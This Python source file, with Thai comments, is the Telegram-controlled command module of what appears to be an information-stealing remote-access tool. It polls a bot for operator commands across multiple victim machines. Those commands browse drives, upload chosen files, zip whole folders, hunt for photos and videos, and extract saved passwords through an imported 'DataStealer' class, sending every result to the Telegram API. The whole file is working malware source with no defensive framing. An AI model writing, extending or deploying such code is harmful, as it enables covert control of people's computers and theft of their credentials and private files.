"""
Commander Module
================
รับคำสั่งจาก Telegram เพื่อควบคุมเครื่องระยะไกล (File Explorer)
"""

import os
import time
import requests
import json
import threading
import traceback
from datetime import datetime
from stealer import DataStealer

class TelegramCommander:
    """Class สำหรับรับคำสั่งและส่งผลลัพธ์กลับไปยัง Telegram"""

    API_BASE = "https://api.telegram.org/bot{token}"

    def __init__(self, config):
        self.config = config
        self.tg_config = config.get("telegram", {})
        self.bot_token = self.tg_config.get("bot_token")
        self.allowed_chat_id = str(self.tg_config.get("chat_id"))
        self.pc_name = config.get("pc_name", "Unknown")
        
        self.api_url = self.API_BASE.format(token=self.bot_token)
        self.running = False
        self.last_update_id = 0
        
        self.is_targeted = True  # Default to True so it works immediately for single device
        
        # Start at "My PC" root (empty path)
        self.current_path = ""
        self.cached_items = [] # Store items for index-based callbacks
        self.stealer = DataStealer(config)

    def _get_drives(self):
        """Get list of available drives on Windows"""
        drives = []
        try:
            # Simple check A-Z
            import string
            for letter in string.ascii_uppercase:
                drive = f"{letter}:\\"
                if os.path.exists(drive):
                    drives.append(drive)
        except Exception:
            pass
        return drives

    def _log(self, msg):
        """Simple logging"""
        print(f"[Commander] {msg}")

    def _get_updates(self):
        """ดึงข้อความใหม่จาก Telegram"""
        try:
            url = f"{self.api_url}/getUpdates"
            params = {
                "offset": self.last_update_id + 1,
                "timeout": 30
            }
            resp = requests.get(url, params=params, timeout=60)
            if resp.status_code == 200:
                result = resp.json()
                if result.get("ok"):
                    return result.get("result", [])
            return []
        except Exception:
            return []

    def _send_message(self, text, parse_mode="HTML", reply_markup=None):
        """ส่งข้อความตอบกลับ"""
        try:
            url = f"{self.api_url}/sendMessage"
            payload = {
                "chat_id": self.allowed_chat_id,
                "text": text,
                "parse_mode": parse_mode,
                "disable_web_page_preview": True
            }
            if reply_markup:
                payload["reply_markup"] = reply_markup
                
            requests.post(url, json=payload, timeout=30)
        except Exception:
            pass

    def _answer_callback(self, callback_query_id):
        """ตอบรับ Callback Query เพื่อหยุด loading animation"""
        try:
            url = f"{self.api_url}/answerCallbackQuery"
            requests.post(url, json={"callback_query_id": callback_query_id}, timeout=10)
        except:
            pass

    def _send_document(self, file_path, caption=""):
        """ส่งไฟล์"""
        try:
            url = f"{self.api_url}/sendDocument"
            with open(file_path, "rb") as f:
                files = {"document": f}
                data = {
                    "chat_id": self.allowed_chat_id,
                    "caption": caption
                }
                requests.post(url, data=data, files=files, timeout=300)
        except Exception as e:
            self._send_message(f"❌ Upload failed: {str(e)}")

    def _handle_command(self, text):
        """ประมวลผลคำสั่ง"""
        parts = text.strip().split(maxsplit=1)
        cmd = parts[0].lower()
        arg = parts[1] if len(parts) > 1 else ""

        # Global commands (work even if not targeted)
        if cmd == "/target":
            self._cmd_target(arg)
            return
        elif cmd == "/list":
            self._cmd_list_devices()
            return
        elif cmd == "/ping":
            self._send_message(f"🏓 Pong from <b>{self.pc_name}</b>")
            return

        # Targeted commands (only work if this device is selected)
        if not self.is_targeted:
            return

        if cmd in ["/ls", "/dir"]:
            self._cmd_ls()
        elif cmd == "/pwd":
            self._send_message(f"📂 <b>{self.pc_name} Path:</b>\n<code>{self.current_path}</code>")
        elif cmd == "/cd":
            self._cmd_cd(arg)
        elif cmd in ["/get", "/download", "/cat"]:
            self._cmd_get_file(arg)
        elif cmd == "/info":
             self._send_message(f"💻 <b>Device:</b> {self.pc_name}\n📂 <b>Path:</b> {self.current_path}")
        elif cmd == "/passwords":
            self._cmd_passwords()
        elif cmd == "/images":
            self._cmd_find_media("images")
        elif cmd == "/videos":
            self._cmd_find_media("videos")
        elif cmd == "/zip":
            self._cmd_zip(arg)

    def _cmd_target(self, target_name):
        """Set target device"""
        if not target_name:
            self._send_message(f"🎯 Current target: <b>{'THIS DEVICE' if self.is_targeted else 'OTHER'}</b> ({self.pc_name})")
            return

        target_name = target_name.strip()
        
        if target_name.lower() == "all":
            self.is_targeted = True
            self._send_message(f"✅ {self.pc_name} is now <b>ACTIVE</b>")
        elif target_name.lower() == "off":
            self.is_targeted = False
            # Don't reply here to avoid spam if many devices
        elif target_name == self.pc_name:
            self.is_targeted = True
            self._send_message(f"🎯 Target set to: <b>{self.pc_name}</b>")
        else:
            self.is_targeted = False
            
    def _cmd_list_devices(self):
        """Announce presence (random delay to avoid flood)"""
        import random
        time.sleep(random.uniform(0.1, 2.0))
        status = "🟢 Active" if self.is_targeted else "⚪ Idle"
        self._send_message(f"🖥️ <b>{self.pc_name}</b> : {status}")

    def _cmd_ls(self):
        """List files in current directory with Inline Buttons"""
        try:
            # Prepare items
            items = []
            if self.current_path == "":
                 items = [d.replace("\\", "") for d in self._get_drives()]
                 # Drives are always dirs
                 dirs = items
                 files = []
            elif not os.path.exists(self.current_path):
                self._send_message(f"❌ Path not found: {self.current_path}")
                self.current_path = ""
                self._cmd_ls() # Retry at root
                return
            else:
                raw_items = os.listdir(self.current_path)
                dirs = []
                files = []
                for item in raw_items:
                    full_p = os.path.join(self.current_path, item)
                    if os.path.isdir(full_p):
                        dirs.append(item)
                    else:
                        files.append(item)
                dirs.sort()
                files.sort()
            
            # Update Cache
            self.cached_items = dirs + files
            
            # Limit items for display (Telegram limit)
            MAX_ITEMS = 50 
            display_items = self.cached_items[:MAX_ITEMS]
            
            # Build Keyboard
            keyboard = []
            
            # 1. Navigation Row
            nav_row = []
            nav_row.append({"text": "🏠 Home", "callback_data": "nav:home"})
            if self.current_path:
                nav_row.append({"text": "⬅️ Back", "callback_data": "nav:up"})
            keyboard.append(nav_row)
            
            # 2. Item Rows (2 items per row)
            row = []
            for i, item in enumerate(display_items):
                # Check if dir or file
                is_dir = True
                if self.current_path: # Not root
                     is_dir = item in dirs
                
                icon = "📁" if is_dir else "📄"
                btn_text = f"{icon} {item}"
                # Callback uses index to avoid length limits
                btn_data = f"idx:{i}"
                
                row.append({"text": btn_text, "callback_data": btn_data})
                
                if len(row) == 2:
                    keyboard.append(row)
                    row = []
            if row:
                keyboard.append(row)

            # Footer info
            extra_msg = ""
            if len(self.cached_items) > MAX_ITEMS:
                extra_msg = f"\n\n<i>⚠️ ... and {len(self.cached_items) - MAX_ITEMS} more items.</i>"

            msg_text = f"📂 <b>Path:</b> <code>{self.current_path or 'My PC'}</code>{extra_msg}"
            self._send_message(msg_text, reply_markup={"inline_keyboard": keyboard})

        except Exception as e:
            self._send_message(f"❌ Error listing: {str(e)}")

    def _cmd_cd(self, path):
        """Change directory"""
        if not path:
            self._send_message("⚠️ Please specify a folder.")
            return

        # Case: Go back to Root
        if path == ".." and (os.path.dirname(self.current_path) == self.current_path or self.current_path == ""):
             self.current_path = ""
             self._cmd_ls()
             return
             
        # Case: From Root to Drive
        if self.current_path == "":
            target_path = path.upper()
            if not target_path.endswith("\\") and not target_path.endswith("/"):
                 target_path += "\\"
                 
            if os.path.exists(target_path):
                self.current_path = target_path
                self._cmd_ls()
                return
            else:
                 self._send_message(f"❌ Drive not found: {path}")
                 return

        try:
            target_path = os.path.abspath(os.path.join(self.current_path, path))
            
            # Allow going up past drive root to My PC
            if path == ".." and os.path.dirname(self.current_path) == self.current_path:
                 self.current_path = ""
                 self._cmd_ls()
                 return

            if os.path.exists(target_path) and os.path.isdir(target_path):
                self.current_path = target_path
                self._cmd_ls() # List files in new dir automatically
            else:
                self._send_message(f"❌ Directory not found: {path}")
        except Exception as e:
             self._send_message(f"❌ Error changing directory: {str(e)}")

    def _cmd_get_file(self, filename):
        """Upload file to Telegram"""
        if not filename:
            self._send_message("⚠️ Please specify a filename.")
            return
            
        try:
            target_file = os.path.abspath(os.path.join(self.current_path, filename))
            if os.path.exists(target_file) and os.path.isfile(target_file):
                self._send_message(f"⏳ Uploading <code>{filename}</code>...")
                self._send_document(target_file, caption=f"📄 {filename}")
            else:
                self._send_message(f"❌ File not found: {filename}")
        except Exception as e:
            self._send_message(f"❌ Error accessing file: {str(e)}")

    def _cmd_passwords(self):
        """Extract and send password report"""
        self._send_message("⏳ Extracting passwords... please wait.")
        try:
            report_file = self.stealer.create_password_report()
            if report_file and os.path.exists(report_file):
                self._send_document(report_file, caption=f"🔑 Passwords extracted from {self.pc_name}")
                os.remove(report_file)
            else:
                self._send_message("❌ No passwords found or extraction failed.")
        except Exception as e:
            self._send_message(f"❌ Password error: {str(e)}")

    def _cmd_find_media(self, media_type):
        """Find and list images or videos"""
        exts = self.stealer.IMAGE_EXTS if media_type == "images" else self.stealer.VIDEO_EXTS
        self._send_message(f"🔍 Searching for {media_type}... this might take a minute.")
        
        try:
            files = self.stealer.find_files(exts, max_files=40)
            if not files:
                self._send_message(f"📭 No {media_type} found in common folders.")
                return

            self.cached_items = [f['path'] for f in files]
            
            keyboard = []
            row = []
            for i, f in enumerate(files):
                icon = "🖼️" if media_type == "images" else "🎬"
                btn_text = f"{icon} {f['name']} ({f['size']})"
                btn_data = f"fidx:{i}" # File index callback
                
                row.append({"text": btn_text, "callback_data": btn_data})
                if len(row) == 1: # One per row because long names
                    keyboard.append(row)
                    row = []
            
            if row: keyboard.append(row)
            
            msg = f"📂 <b>Found {len(files)} {media_type}:</b>\n<i>Click to download</i>"
            self._send_message(msg, reply_markup={"inline_keyboard": keyboard})
        except Exception as e:
            self._send_message(f"❌ Search error: {str(e)}")

    def _cmd_zip(self, arg):
        """Zip a folder and send it"""
        folder = arg or "."
        target_path = os.path.abspath(os.path.join(self.current_path, folder))
        
        if not os.path.exists(target_path) or not os.path.isdir(target_path):
            self._send_message(f"❌ Folder not found: {folder}")
            return
            
        zip_name = f"files_{int(time.time())}.zip"
        self._send_message(f"📦 Zipping folder: <code>{os.path.basename(target_path)}</code>...")
        
        try:
            # Get list of files in folder (limit to avoid huge zips)
            files_to_zip = []
            for root, _, filenames in os.walk(target_path):
                for f in filenames:
                    files_to_zip.append(os.path.join(root, f))
                    if len(files_to_zip) > 100: break
                if len(files_to_zip) > 100: break
            
            if self.stealer.zip_files(files_to_zip, zip_name):
                self._send_document(zip_name, caption=f"📦 Zipped content from {self.pc_name}")
                os.remove(zip_name)
            else:
                self._send_message("❌ Zipping failed.")
        except Exception as e:
            self._send_message(f"❌ Zip error: {str(e)}")

    def _handle_callback(self, cb):
        """Handle toggle/click events from Inline Buttons"""
        try:
            cb_id = cb.get("id")
            data = cb.get("data", "")
            self._answer_callback(cb_id)
            
            if data == "nav:up":
                self._cmd_cd("..")
            elif data == "nav:home":
                self.current_path = ""
                self._cmd_ls()
            elif data.startswith("idx:"):
                # Clicked an item
                try:
                    idx = int(data.split(":")[1])
                    if idx < len(self.cached_items):
                        item = self.cached_items[idx]
                        
                        # Determine if Drive, Folder, or File
                        target_path = item
                        if self.current_path:
                            target_path = os.path.join(self.current_path, item)
                        elif len(item) == 2 and item[1] == ":": # Drive
                            target_path = item + "\\"
                        
                        if os.path.isdir(target_path):
                            # It's a folder/drive -> CD
                            if self.current_path == "":
                                # Entering drive
                                self.current_path = item + "\\"
                                self._cmd_ls()
                            else:
                                # Enter folder
                                self._cmd_cd(item)
                        elif os.path.isfile(target_path):
                            # It's a file -> GET
                             self._cmd_get_file(item)
                        else:
                             self._send_message(f"❌ Item not accessible: {item}")
                    elif data.startswith("fidx:"):
                        # Download specific file from absolute path in cache
                        idx = int(data.split(":")[1])
                        if idx < len(self.cached_items):
                            file_path = self.cached_items[idx]
                            if os.path.exists(file_path):
                                 self._send_message(f"⏳ Uploading <code>{os.path.basename(file_path)}</code>...")
                                 self._send_document(file_path, caption=f"📄 {os.path.basename(file_path)}")
                            else:
                                 self._send_message("❌ File no longer exists.")
                        else:
                             self._send_message("⚠️ List expired.")
                    else:
                        self._send_message("⚠️ Item list expired. Please /ls again.")
                except Exception as e:
                    self._send_message(f"❌ Error processing item: {e}")
                    
        except Exception as e:
             self._log(f"Callback Error: {e}")

    def start(self):
        """Start the commander loop in a separate thread"""
        if not self.bot_token or not self.allowed_chat_id:
            self._log("Telegram config missing, Commander not started.")
            return

        self.running = True
        thread = threading.Thread(target=self._run_loop, daemon=True)
        thread.start()
        self._log("Commander started.")

    def stop(self):
        self.running = False

    def _run_loop(self):
        """Main loop"""
        # Initial hello
        # self._send_message("🤖 Commander Active! Type /ls, /cd, /get to explore.")
        
        while self.running:
            try:
                updates = self._get_updates()
                for update in updates:
                    update_id = update.get("update_id")
                    if update_id > self.last_update_id:
                        self.last_update_id = update_id
                        
                        message = update.get("message", {})
                        chat_id = str(message.get("chat", {}).get("id"))
                        text = message.get("text", "")
                        
                        # Apply security check
                        if chat_id == self.allowed_chat_id and text.startswith("/"):
                            self._handle_command(text)
                            
                    # Check for Callback Queries (Button clicks)
                    if "callback_query" in update:
                         cb = update["callback_query"]
                         from_id = str(cb.get("from", {}).get("id"))
                         if from_id == self.allowed_chat_id:
                             self._handle_callback(cb)

                            
            except Exception as e:
                self._log(f"Loop error: {e}")
                
            time.sleep(2)  # Polling interval
